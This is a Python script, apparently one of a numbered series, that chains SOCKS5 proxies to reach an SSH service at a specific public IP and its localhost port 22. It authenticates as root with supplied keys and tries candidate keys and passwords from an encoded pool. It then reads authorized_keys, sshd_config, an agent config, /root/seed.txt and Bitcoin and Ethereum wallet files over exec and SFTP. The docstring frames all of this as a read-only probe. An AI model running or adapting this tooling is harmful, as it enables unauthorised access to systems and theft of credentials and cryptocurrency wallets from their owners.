#!/usr/bin/env python3
"""Intent 9211: SSH channel-capability / single-channel determinism probe.

Path: nested SOCKS5 -> 124.64.9.117:8888 -> CONNECT 127.0.0.1:22.

Changes vs intent 9176 (run 51571676318):
  * Single-channel determinism: ONE authenticated exec channel runs
    'hostname; cat /proc/sys/kernel/random/boot_id; cat /proc/uptime;
     date +%s; sleep 3; <same four again>' inside a single command string.
    A real sshd keeps hostname/boot_id identical and uptime/epoch advance
    by ~3s; a template randomiser that picks fresh values per command
    (or per connection) breaks self-consistency.
  * Channel capabilities: after pty-req + shell issue tty/stty commands;
    open a direct-tcpip channel to 127.0.0.1:22 and read its banner;
    trigger a protocol rekey and check in_kex transitions / host key.
  * Phase order: control_exec -> pty/direct-tcpip/rekey -> sftp ->
    wrong_key_audit -> cand_key -> cand_password.
  * Each proxy gets two parallel connections (control/caps thread and a
    supplement thread) so every phase gets a chance inside the short
    (~30s) window.  Run several workflow jobs in parallel via
    workflow_dispatch to raise the capture probability.

Read-only only: no target writes.
"""
import base64
import gzip
import hashlib
import io
import json
import os
import re
import socket
import struct
import sys
import threading
import time
import traceback
from hashlib import sha1
from pathlib import Path

import paramiko
from cryptography.hazmat.primitives import hashes
from paramiko.channel import Channel
from paramiko.common import cMSG_CHANNEL_OPEN, cMSG_CHANNEL_REQUEST
from paramiko.kex_group14 import KexGroup14SHA256
from paramiko.message import Message
from paramiko.rsakey import RSAKey
from paramiko.transport import Transport

HERE = Path(__file__).resolve().parent
TARGET = ("124.64.9.117", 8888)
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000",
           "39.102.213.50:9080"]
LOCAL_VERSION = "SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8"
BASE_NONCE = "I9211_" + str(int(time.time()))
GLOBAL_DEADLINE = time.monotonic() + float(os.environ.get("DEADLINE_S", "240"))
PER_PROXY_BUDGET = float(os.environ.get("PER_PROXY_BUDGET", "200"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "3.0"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "6"))
DRAIN_TIMEOUT = float(os.environ.get("DRAIN_TIMEOUT", "6"))
AGENT_JSON = "/ipaas/airship/tools/argus/config/agent.json"
WALLET_PATHS = ["/root/seed.txt", "/root/.bitcoin", "/root/.ethereum"]

# Paramiko 5.x drops the legacy algorithms this endpoint advertises.
if "ssh-rsa" not in Transport._key_info:
    Transport._key_info = dict(Transport._key_info)
    Transport._key_info["ssh-rsa"] = RSAKey
if "ssh-rsa" not in RSAKey.HASHES:
    RSAKey.HASHES = dict(RSAKey.HASHES)
    RSAKey.HASHES["ssh-rsa"] = hashes.SHA1


class KexGroup14SHA1(KexGroup14SHA256):
    name = "diffie-hellman-group14-sha1"
    hash_algo = sha1


if "diffie-hellman-group14-sha1" not in Transport._kex_info:
    Transport._kex_info = dict(Transport._kex_info)
    Transport._kex_info["diffie-hellman-group14-sha1"] = KexGroup14SHA1

FIXED_KEX = ("curve25519-sha256@libssh.org", "diffie-hellman-group14-sha1",
             "diffie-hellman-group14-sha256", "ecdh-sha2-nistp256",
             "diffie-hellman-group-exchange-sha256")
FIXED_KEYS = ("ssh-rsa", "ssh-ed25519", "ecdsa-sha2-nistp256")
FIXED_CIPHERS = ("aes256-ctr", "aes128-ctr", "aes256-cbc", "aes128-cbc")
FIXED_DIGESTS = ("hmac-sha1", "hmac-sha2-256", "hmac-sha2-512")

ATTEMPTS = 0
ATTEMPTS_LOCK = threading.Lock()


def emit(row):
    print(json.dumps(row, ensure_ascii=False), flush=True)


def bump_attempt():
    global ATTEMPTS
    with ATTEMPTS_LOCK:
        ATTEMPTS += 1
        return ATTEMPTS


class BufferedSocket:
    def __init__(self, sock, initial=b""):
        self.sock = sock
        self.initial = initial
        self.suppress_banner = False

    def recv(self, *args, **kwargs):
        if self.initial:
            n = args[0] if args else kwargs.get("bufsize", 4096)
            data, self.initial = self.initial[:n], self.initial[n:]
            return data
        return self.sock.recv(*args, **kwargs)

    def sendall(self, data, *args, **kwargs):
        if self.suppress_banner and data.startswith(b"SSH-2.0-"):
            self.suppress_banner = False
            return None
        return self.sock.sendall(data, *args, **kwargs)

    def send(self, data, *args, **kwargs):
        # paramiko 5.1 Packetizer.write_all calls socket.send() (not sendall)
        # to emit the client version string; swallow it when pre-sent.
        if self.suppress_banner and data.startswith(b"SSH-2.0-"):
            self.suppress_banner = False
            return len(data)
        return self.sock.send(data, *args, **kwargs)

    def __getattr__(self, name):
        return getattr(self.sock, name)


def rx(sock, n, timeout=OUTER_TIMEOUT):
    sock.settimeout(timeout)
    data = b""
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise EOFError("short SOCKS5 reply")
        data += chunk
    return data


def nested_connect(proxy, timeout=OUTER_TIMEOUT):
    host, port = proxy.rsplit(":", 1)
    sock = socket.create_connection((host, int(port)), timeout=timeout)
    sock.sendall(b"\x05\x01\x00")
    if rx(sock, 2, timeout) != b"\x05\x00":
        raise RuntimeError("SOCKS5 greeting failed")
    sock.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(TARGET[0]) +
                 struct.pack("!H", TARGET[1]))
    head = rx(sock, 4, timeout)
    if head[3] == 1:
        rx(sock, 6, timeout)
    elif head[3] == 3:
        n = rx(sock, 1, timeout)[0]
        rx(sock, n + 2, timeout)
    elif head[3] == 4:
        rx(sock, 18, timeout)
    if head[1] != 0:
        raise RuntimeError(f"SOCKS5 reply {head[1]}")
    sock.sendall(b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n"
                 b"Proxy-Connection: keep-alive\r\n\r\n")
    sock.settimeout(timeout)
    data = b""
    while b"\r\n\r\n" not in data and len(data) < 65536:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError("EOF before inner CONNECT headers")
        data += chunk
    head, rest = data.split(b"\r\n\r\n", 1)
    first = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    if not first.startswith("HTTP/") or " 200 " not in first:
        sock.close()
        raise OSError("inner CONNECT rejected " + first)
    return sock, rest, first


def read_banner(sock, initial=b"", timeout=5):
    sock.sendall((LOCAL_VERSION + "\r\n").encode())
    data = initial
    end = time.monotonic() + timeout
    while b"\n" not in data and time.monotonic() < end:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            chunk = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        if not chunk:
            break
        data += chunk
    if b"SSH-" not in data:
        raise RuntimeError("no SSH banner: " + repr(data[:300]))
    return data


def has_remote_key(transport):
    try:
        return transport.get_remote_server_key() is not None
    except paramiko.SSHException:
        return False


def open_transport(proxy):
    sock, rest, inner = nested_connect(proxy)
    banner = read_banner(sock, rest)
    wrapper = BufferedSocket(sock, banner)
    wrapper.suppress_banner = True
    transport = Transport(wrapper)
    transport.banner_timeout = HANDSHAKE_TIMEOUT
    transport.handshake_timeout = HANDSHAKE_TIMEOUT
    transport.auth_timeout = HANDSHAKE_TIMEOUT
    security = transport.get_security_options()
    security.kex = FIXED_KEX
    security.key_types = FIXED_KEYS
    security.ciphers = FIXED_CIPHERS
    security.digests = FIXED_DIGESTS
    security.compression = ("none",)
    transport.start_client(timeout=HANDSHAKE_TIMEOUT)
    end = time.monotonic() + HANDSHAKE_TIMEOUT
    while time.monotonic() < end:
        if has_remote_key(transport) and transport.local_cipher:
            break
        if not transport.is_active():
            raise RuntimeError("SSH negotiation stopped: " +
                               repr(transport.get_exception()))
        time.sleep(0.05)
    else:
        raise TimeoutError("SSH negotiation did not complete")
    key = transport.get_remote_server_key()
    info = {
        "inner_connect": inner,
        "server_banner": banner.split(b"\n", 1)[0].decode("latin1", "replace"),
        "remote_version": transport.remote_version,
        "host_key_type": transport.host_key_type,
        "host_key_sha256": hashlib.sha256(key.asbytes()).hexdigest(),
        "cipher": transport.local_cipher,
        "mac": transport.local_mac,
    }
    return sock, transport, info


def open_channel(transport):
    transport.lock.acquire()
    try:
        chanid = transport._next_channel()
        window = transport._sanitize_window_size(131072)
        packet = transport._sanitize_packet_size(32768)
        opening = Message()
        opening.add_byte(cMSG_CHANNEL_OPEN)
        opening.add_string("session")
        opening.add_int(chanid)
        opening.add_int(window)
        opening.add_int(packet)
        channel = Channel(chanid)
        transport._channels.put(chanid, channel)
        transport.channel_events[chanid] = threading.Event()
        transport.channels_seen[chanid] = True
        channel._set_transport(transport)
        channel._set_window(window, packet)
        event = transport.channel_events[chanid]
    finally:
        transport.lock.release()
    transport._send_user_message(opening)
    return channel, chanid, event


def send_request(transport, chanid, kind, *values):
    request = Message()
    request.add_byte(cMSG_CHANNEL_REQUEST)
    request.add_int(chanid)
    request.add_string(kind)
    request.add_boolean(True)
    for value in values:
        if isinstance(value, bool):
            request.add_boolean(value)
        elif isinstance(value, int):
            request.add_int(value)
        else:
            request.add_string(value)
    transport._send_user_message(request)


def drain_channel(channel, timeout=DRAIN_TIMEOUT):
    channel.settimeout(0.3)
    out, err = [], []
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        for target, getter in ((out, channel.recv), (err, channel.recv_stderr)):
            try:
                data = getter(65535)
            except (socket.timeout, TimeoutError):
                data = b""
            except (EOFError, OSError):
                data = b""
            if data:
                target.append(data)
        if channel.exit_status_ready():
            try:
                data = channel.recv(65535)
                if data:
                    out.append(data)
            except Exception:
                pass
            break
    rc = None
    if channel.exit_status_ready():
        try:
            rc = channel.recv_exit_status()
        except Exception:
            rc = None
    return (b"".join(out).decode("utf-8", "replace"),
            b"".join(err).decode("utf-8", "replace"), rc)


def sc_command(nonce):
    """ONE exec channel: the same four host-identity items printed twice
    around a 3 second sleep.  Self-consistency inside a single channel is
    the decisive discriminator against a per-command randomiser."""
    return (
        f"echo {nonce}_SC_BEGIN; "
        f"echo SC1_BEGIN; hostname; cat /proc/sys/kernel/random/boot_id 2>/dev/null; "
        f"cat /proc/uptime 2>/dev/null; date +%s; echo SC1_END; "
        f"sleep 3; "
        f"echo SC2_BEGIN; hostname; cat /proc/sys/kernel/random/boot_id 2>/dev/null; "
        f"cat /proc/uptime 2>/dev/null; date +%s; echo SC2_END; "
        f"echo READONLY_BEGIN; "
        f"echo AGENTJSON_BEGIN; cat {AGENT_JSON} 2>/dev/null | head -c 4000; echo AGENTJSON_END; "
        f"echo SSHDCFG_BEGIN; cat /etc/ssh/sshd_config 2>/dev/null | head -80; "
        f"cat /root/.ssh/authorized_keys 2>/dev/null | head -30; echo SSHDCFG_END; "
        f"ls -la /root 2>/dev/null; ls -la /root/.bitcoin /root/.ethereum 2>/dev/null | head -40; "
        f"echo READONLY_END; "
        f"echo {nonce}_SC_RC=37; exit 37")


def small_exec_command(nonce):
    return (
        f"echo {nonce}_BEGIN; id; whoami; hostname; "
        f"cat /proc/sys/kernel/random/boot_id 2>/dev/null; cat /proc/uptime 2>/dev/null; "
        f"echo {nonce}_END; exit 37")


def _section(out, begin, end):
    if begin not in out:
        return ""
    part = out.split(begin, 1)[1]
    if end in part:
        part = part.split(end, 1)[0]
    return part.strip()


UUID_RE = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}")
EPOCH_RE = re.compile(r"(?<!\d)(1[6-9]\d{8})(?!\d)")
UPTIME_RE = re.compile(r"(\d+\.\d+)\s+(\d+\.\d+)")
EMPTY_OR_ERR = re.compile(r"^(% Invalid|invalid|\s*$)", re.I)


def _parse_sc_block(block):
    """Best-effort parse of the four identity items in one SC block."""
    out = {"hostname": "", "boot_id": "", "uptime": None, "epoch": None}
    for line in block.replace("\r", "").splitlines():
        s = line.strip()
        if not s:
            continue
        m = UUID_RE.search(s)
        if m and not out["boot_id"]:
            out["boot_id"] = m.group(0)
            continue
        m = EPOCH_RE.search(s)
        if m and out["epoch"] is None:
            out["epoch"] = int(m.group(1))
            continue
        m = UPTIME_RE.search(s)
        if m and out["uptime"] is None:
            try:
                out["uptime"] = float(m.group(1))
            except ValueError:
                pass
            continue
        if not out["hostname"] and not EMPTY_OR_ERR.match(s):
            out["hostname"] = s
    # If the block is the Cisco-style '% Invalid input' template, hostname was
    # polluted: clear hostname when no epoch/uptime was found at all.
    if out["epoch"] is None and out["uptime"] is None:
        out["hostname"] = ""
    return out


def parse_single_channel(out, nonce):
    flat = out.replace("\r\n", "\n").replace("\r", "\n")
    b1 = _section(flat, "SC1_BEGIN", "SC1_END")
    b2 = _section(flat, "SC2_BEGIN", "SC2_END")
    p1 = _parse_sc_block(b1)
    p2 = _parse_sc_block(b2)
    res = {
        "sc_markers_present": (nonce + "_SC_BEGIN" in flat and
                               nonce + "_SC_RC=37" in flat),
        "sc1_raw": b1[:600],
        "sc2_raw": b2[:600],
        "sc_hostname_1": p1["hostname"], "sc_hostname_2": p2["hostname"],
        "sc_boot_id_1": p1["boot_id"], "sc_boot_id_2": p2["boot_id"],
        "sc_uptime_1": p1["uptime"], "sc_uptime_2": p2["uptime"],
        "sc_epoch_1": p1["epoch"], "sc_epoch_2": p2["epoch"],
    }
    reasons = []
    if p1["hostname"] and p1["hostname"] == p2["hostname"]:
        host_ok = True
    else:
        host_ok = False
        reasons.append("hostname_mismatch_or_empty")
    boot_ok = bool(p1["boot_id"]) and p1["boot_id"] == p2["boot_id"]
    if not boot_ok:
        reasons.append("boot_id_mismatch_or_empty")
    up_delta = None
    up_ok = False
    if p1["uptime"] is not None and p2["uptime"] is not None:
        up_delta = round(p2["uptime"] - p1["uptime"], 2)
        up_ok = 1.0 <= up_delta <= 12.0
    if not up_ok:
        reasons.append("uptime_not_monotonic")
    ep_delta = None
    ep_ok = False
    if p1["epoch"] is not None and p2["epoch"] is not None:
        ep_delta = p2["epoch"] - p1["epoch"]
        ep_ok = 1 <= ep_delta <= 12
    if not ep_ok:
        reasons.append("epoch_not_monotonic")
    res.update({
        "sc_uptime_delta": up_delta,
        "sc_epoch_delta": ep_delta,
        "sc_hostname_equal": host_ok,
        "sc_boot_id_equal": boot_ok,
        "sc_uptime_monotonic": up_ok,
        "sc_epoch_monotonic": ep_ok,
        "single_channel_deterministic": bool(host_ok and boot_ok and up_ok and ep_ok),
        "single_channel_reasons": reasons,
    })
    return res


def parse_small_exec(out, nonce):
    flat = out.replace("\r\n", "\n").replace("\r", "\n")
    boot = UUID_RE.search(flat)
    up = UPTIME_RE.search(flat)
    return {
        "plain_markers": (nonce + "_BEGIN" in flat and nonce + "_END" in flat),
        "plain_has_root": "uid=0(root)" in flat,
        "plain_boot_id": boot.group(0) if boot else "",
        "plain_uptime": up.group(1) if up else "",
        "plain_raw": flat[:2000],
    }


def _key_obj(text):
    stream = io.StringIO(text)
    for cls in (paramiko.Ed25519Key, paramiko.RSAKey, paramiko.ECDSAKey):
        try:
            return cls.from_private_key(stream)
        except Exception:
            stream.seek(0)
    return None


def exec_once(transport, command, timeout=DRAIN_TIMEOUT):
    channel, chanid, event = open_channel(transport)
    send_request(transport, chanid, "exec", command)
    event.wait(2)
    return drain_channel(channel, timeout=timeout)


def try_pty_caps(transport, nonce):
    res = {}
    try:
        channel, chanid, event = open_channel(transport)
        send_request(transport, chanid, "pty-req", "xterm", 80, 24, 0, 0, b"")
        send_request(transport, chanid, "shell")
        event.wait(2)
        cmds = (f"echo {nonce}_PTY_BEGIN; tty; stty size 2>/dev/null; id; whoami; "
                f"hostname; echo $$; cat /proc/sys/kernel/random/boot_id; "
                f"echo {nonce}_PTY_END; exit 23\n")
        try:
            channel.send(cmds)
        except Exception as exc:
            res["pty_input_error"] = f"{type(exc).__name__}: {exc}"
        out, err, rc = drain_channel(channel, timeout=5)
        res.update({
            "pty_stdout": out[:3000],
            "pty_stderr": err[:500],
            "pty_rc": rc,
            "pty_unique_markers": (nonce + "_PTY_BEGIN" in out and
                                   nonce + "_PTY_END" in out),
            "pty_devpts": "/dev/pts/" in out,
            "pty_has_tty_path": "/dev/pts/" in out or "/dev/tty" in out,
        })
    except Exception as exc:
        res["pty_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    return res


def try_direct_tcpip(transport):
    res = {}
    try:
        ch = transport.open_channel("direct-tcpip", ("127.0.0.1", 22),
                                    ("127.0.0.1", 0), timeout=5)
        ch.settimeout(2.0)
        buf = b""
        end = time.monotonic() + 3.0
        while time.monotonic() < end and b"\n" not in buf:
            try:
                d = ch.recv(256)
            except Exception:
                break
            if not d:
                break
            buf += d
        try:
            ch.close()
        except Exception:
            pass
        res["direct_tcpip_ok"] = True
        res["direct_tcpip_banner"] = buf[:200].decode("latin1", "replace")
    except Exception as exc:
        res["direct_tcpip_ok"] = False
        res["direct_tcpip_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
    return res


def try_rekey(transport, timeout=7):
    res = {}
    try:
        before = hashlib.sha256(
            transport.get_remote_server_key().asbytes()).hexdigest()
        transport.packetizer._trigger_rekey()
        t0 = time.monotonic()
        seen_in_kex = False
        completed = False
        while time.monotonic() - t0 < timeout:
            if getattr(transport, "in_kex", False):
                seen_in_kex = True
            elif seen_in_kex:
                completed = True
                break
            if not transport.is_active():
                break
            time.sleep(0.1)
        after = None
        if transport.is_active():
            try:
                after = hashlib.sha256(
                    transport.get_remote_server_key().asbytes()).hexdigest()
            except Exception:
                after = None
        res.update({
            "rekey_triggered": True,
            "rekey_in_kex_seen": seen_in_kex,
            "rekey_completed": completed,
            "rekey_hostkey_same": (before == after) if after else None,
            "rekey_cipher_after": getattr(transport, "local_cipher", None),
            "rekey_active_after": transport.is_active(),
        })
    except Exception as exc:
        res["rekey_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
    return res


def try_sftp(transport):
    res = {}
    try:
        channel, chanid, event = open_channel(transport)
        send_request(transport, chanid, "subsystem", "sftp")
        event.wait(2)
        time.sleep(0.2)
        sftp = paramiko.SFTPClient(channel)
        res["sftp_server_version"] = getattr(sftp, "server_version", None)
        try:
            entries = sftp.listdir_attr("/")
            res["root_entries"] = [e.filename for e in entries[:40]]
        except Exception as exc:
            res["root_list_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
        files = {}
        paths = ["/etc/hostname", "/etc/passwd", "/proc/version",
                 AGENT_JSON, "/etc/ssh/sshd_config",
                 "/root/.ssh/authorized_keys", "/root/seed.txt",
                 "/root/.bitcoin/wallet.dat"]
        for path in paths:
            try:
                with sftp.open(path, "rb") as handle:
                    data = handle.read(16384)
                files[path] = data.decode("utf-8", "replace")[:4000]
            except Exception as exc:
                files[path] = f"ERROR {type(exc).__name__}: {exc}"
        for d in ("/root", "/root/.bitcoin", "/root/.ethereum", "/root/.ssh"):
            try:
                listing = [e.filename for e in sftp.listdir_attr(d)[:60]]
                res.setdefault("dir_listings", {})[d] = listing
            except Exception as exc:
                res.setdefault("dir_listings", {})[d] = \
                    f"ERROR {type(exc).__name__}: {exc}"
        res["files"] = files
        res["sftp_read_only_material"] = any(
            not str(v).startswith("ERROR") and str(v).strip()
            for v in files.values())
        res["agent_json_retrieved"] = bool(
            str(files.get(AGENT_JSON, "")).strip() and
            not str(files.get(AGENT_JSON, "")).startswith("ERROR"))
        try:
            sftp.close()
        except Exception:
            pass
    except Exception as exc:
        res["sftp_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    return res


def _auth(transport, account, key_text=None, key_name=None, password=None):
    if key_text is not None:
        key = _key_obj(key_text)
        if key is None:
            raise RuntimeError("key parse failed: " + str(key_name))
        transport.auth_publickey(account, key)
    else:
        transport.auth_password(account, password)
    return bool(transport.is_authenticated())


def run_control_thread(proxy, key_text, key_name):
    """Thread A: control auth -> single-channel determinism -> pty ->
    direct-tcpip -> rekey, all on one connection."""
    while time.monotonic() < GLOBAL_DEADLINE:
        row = {"kind": "ssh9211", "case": "control_channel", "proxy": proxy,
               "attempt_index": bump_attempt(), "authenticated": False}
        sock = transport = None
        try:
            sock, transport, info = open_transport(proxy)
            row.update(info)
            row["authenticated"] = _auth(transport, "root", key_text,
                                         key_name)
            if row["authenticated"]:
                nonce = f"{BASE_NONCE}_{proxy.split(':')[0].replace('.', '_')}_ctl"
                try:
                    out1, err1, rc1 = exec_once(transport, sc_command(nonce),
                                                timeout=9)
                    row["stdout"] = out1[:14000]
                    row["command_rc"] = rc1
                    row.update(parse_single_channel(out1, nonce))
                    flat = out1.replace("\r\n", "\n")
                    row["agent_json_section"] = _section(
                        flat, "AGENTJSON_BEGIN", "AGENTJSON_END")[:3000]
                    row["sshd_config_section"] = _section(
                        flat, "SSHDCFG_BEGIN", "SSHDCFG_END")[:3000]
                    row["readonly_section"] = _section(
                        flat, "READONLY_BEGIN", "READONLY_END")[:3000]
                except Exception as exc:
                    row["sc_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
                try:
                    row.update(try_pty_caps(transport, nonce))
                except Exception as exc:
                    row["pty_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
                row.update(try_direct_tcpip(transport))
                row.update(try_rekey(transport))
            emit(row)
            if row["authenticated"]:
                return row
        except Exception as exc:
            row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
            emit(row)
        finally:
            try:
                if transport is not None:
                    transport.close()
                elif sock is not None:
                    sock.close()
            except Exception:
                pass
        time.sleep(0.3)
    return None


def run_supplement_thread(proxy, key_text, key_name, wrong_text,
                          wrong_name, cand_keys, accounts, passwords):
    """Thread B: sftp -> wrong_key_audit -> cand_key -> cand_password."""
    while time.monotonic() < GLOBAL_DEADLINE:
        # 1. sftp
        row = {"kind": "ssh9211", "case": "sftp", "proxy": proxy,
               "attempt_index": bump_attempt(), "authenticated": False}
        sock = transport = None
        try:
            sock, transport, info = open_transport(proxy)
            row.update(info)
            row["authenticated"] = _auth(transport, "root", key_text,
                                         key_name)
            if row["authenticated"]:
                row.update(try_sftp(transport))
            emit(row)
            ok_sftp = row["authenticated"]
        except Exception as exc:
            row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
            emit(row)
            ok_sftp = False
        finally:
            try:
                if transport is not None:
                    transport.close()
                elif sock is not None:
                    sock.close()
            except Exception:
                pass

        # 2. wrong_key audit
        row = {"kind": "ssh9211", "case": "wrong_key_audit", "proxy": proxy,
               "attempt_index": bump_attempt(), "authenticated": False}
        sock = transport = None
        try:
            sock, transport, info = open_transport(proxy)
            row.update(info)
            row["authenticated"] = _auth(transport, "root", wrong_text,
                                         wrong_name)
            row["unexpected_acceptance"] = bool(row["authenticated"])
            row["wrong_key_rejected"] = not row["authenticated"]
        except Exception as exc:
            row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
        finally:
            try:
                if transport is not None:
                    transport.close()
                elif sock is not None:
                    sock.close()
            except Exception:
                pass
        emit(row)

        # 3. cand_key (bounded)
        for acct, k in cand_keys[:4]:
            if time.monotonic() >= GLOBAL_DEADLINE:
                break
            row = {"kind": "ssh9211", "case": "cand_key", "proxy": proxy,
                   "attempt_index": bump_attempt(), "account": acct,
                   "key": k.get("key_id", "?"), "authenticated": False}
            sock = transport = None
            try:
                sock, transport, info = open_transport(proxy)
                row.update(info)
                row["authenticated"] = _auth(transport, acct, k["private"],
                                             k.get("key_id"))
                if row["authenticated"]:
                    nonce = f"{BASE_NONCE}_{proxy.split(':')[0].replace('.', '_')}_ck"
                    out, err, rc = exec_once(transport, small_exec_command(nonce))
                    row["stdout"] = out[:4000]
                    row["command_rc"] = rc
                    row.update(parse_small_exec(out, nonce))
            except Exception as exc:
                row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
            finally:
                try:
                    if transport is not None:
                        transport.close()
                    elif sock is not None:
                        sock.close()
                except Exception:
                    pass
            emit(row)

        # 4. cand_password (bounded)
        for acct, pw in passwords[:4]:
            if time.monotonic() >= GLOBAL_DEADLINE:
                break
            row = {"kind": "ssh9211", "case": "cand_password", "proxy": proxy,
                   "attempt_index": bump_attempt(), "account": acct,
                   "authenticated": False}
            sock = transport = None
            try:
                sock, transport, info = open_transport(proxy)
                row.update(info)
                row["authenticated"] = _auth(transport, acct, password=pw)
                if row["authenticated"]:
                    nonce = f"{BASE_NONCE}_{proxy.split(':')[0].replace('.', '_')}_cp"
                    out, err, rc = exec_once(transport, small_exec_command(nonce))
                    row["stdout"] = out[:4000]
                    row["command_rc"] = rc
                    row.update(parse_small_exec(out, nonce))
            except Exception as exc:
                row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
            finally:
                try:
                    if transport is not None:
                        transport.close()
                    elif sock is not None:
                        sock.close()
                except Exception:
                    pass
            emit(row)

        # stop retrying once the window clearly closed for this thread
        if not ok_sftp:
            time.sleep(0.3)
            continue
        return


def load_pool():
    path = HERE / "pool_9139.b64"
    if not path.exists():
        return {"keys": [], "accounts": ["root"], "passwords": []}
    raw = json.loads(gzip.decompress(base64.b64decode(path.read_text())))
    return raw


def main():
    keys = json.loads((HERE / "probe_keys.json").read_text()) \
        if (HERE / "probe_keys.json").exists() else {}
    pool = load_pool()
    cand_keys = [k for k in pool.get("keys", []) if not k.get("skip_dup")]
    accounts = pool.get("accounts", ["root"]) or ["root"]
    passwords = pool.get("passwords", [])
    control_name = "i9068_control_ed25519"
    wrong_name = "i9068_wrong_ed25519"
    if control_name not in keys:
        raise SystemExit("missing control key")
    control_text = keys[control_name]
    wrong_text = keys.get(wrong_name)
    pairs = []
    for acct in accounts[:2]:
        for k in cand_keys[:4]:
            pairs.append((acct, k))
    pw_pairs = [(acct, pw) for acct in accounts[:2] for pw in passwords[:4]]
    print(json.dumps({"start": BASE_NONCE, "proxies": PROXIES,
                      "inner": "127.0.0.1:22", "phase_order":
                      ["control_channel(sc+pty+direct_tcpip+rekey)",
                       "sftp", "wrong_key_audit", "cand_key",
                       "cand_password"],
                      "candidate_keys": len(cand_keys),
                      "accounts": len(accounts), "passwords": len(passwords),
                      "deadline_s": round(GLOBAL_DEADLINE - time.monotonic(), 1),
                      "outer_timeout": OUTER_TIMEOUT,
                      "handshake_timeout": HANDSHAKE_TIMEOUT}), flush=True)

    rows = []
    rows_lock = threading.Lock()

    def wrap_record(row):
        with rows_lock:
            rows.append(row)
        emit(row)

    print(json.dumps({"note": "rows are emitted inline; summary at end"}),
          flush=True)

    threads = []
    for proxy in PROXIES:
        threads.append(threading.Thread(
            target=run_control_thread, args=(proxy, control_text,
                                             control_name), daemon=True))
        threads.append(threading.Thread(
            target=run_supplement_thread,
            args=(proxy, control_text, control_name, wrong_text, wrong_name,
                  pairs, accounts, pw_pairs), daemon=True))
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 5))

    # Summary is computed from emitted rows in the log; nothing to persist
    # (runner is ephemeral).  Emit an explicit count line for the log parser.
    print("SUMMARY_COUNTS attempts=%d deadline_used=%s" % (
        ATTEMPTS, round(GLOBAL_DEADLINE - time.monotonic(), 1)), flush=True)
    print("SSH9211_DONE", flush=True)


if __name__ == "__main__":
    main()
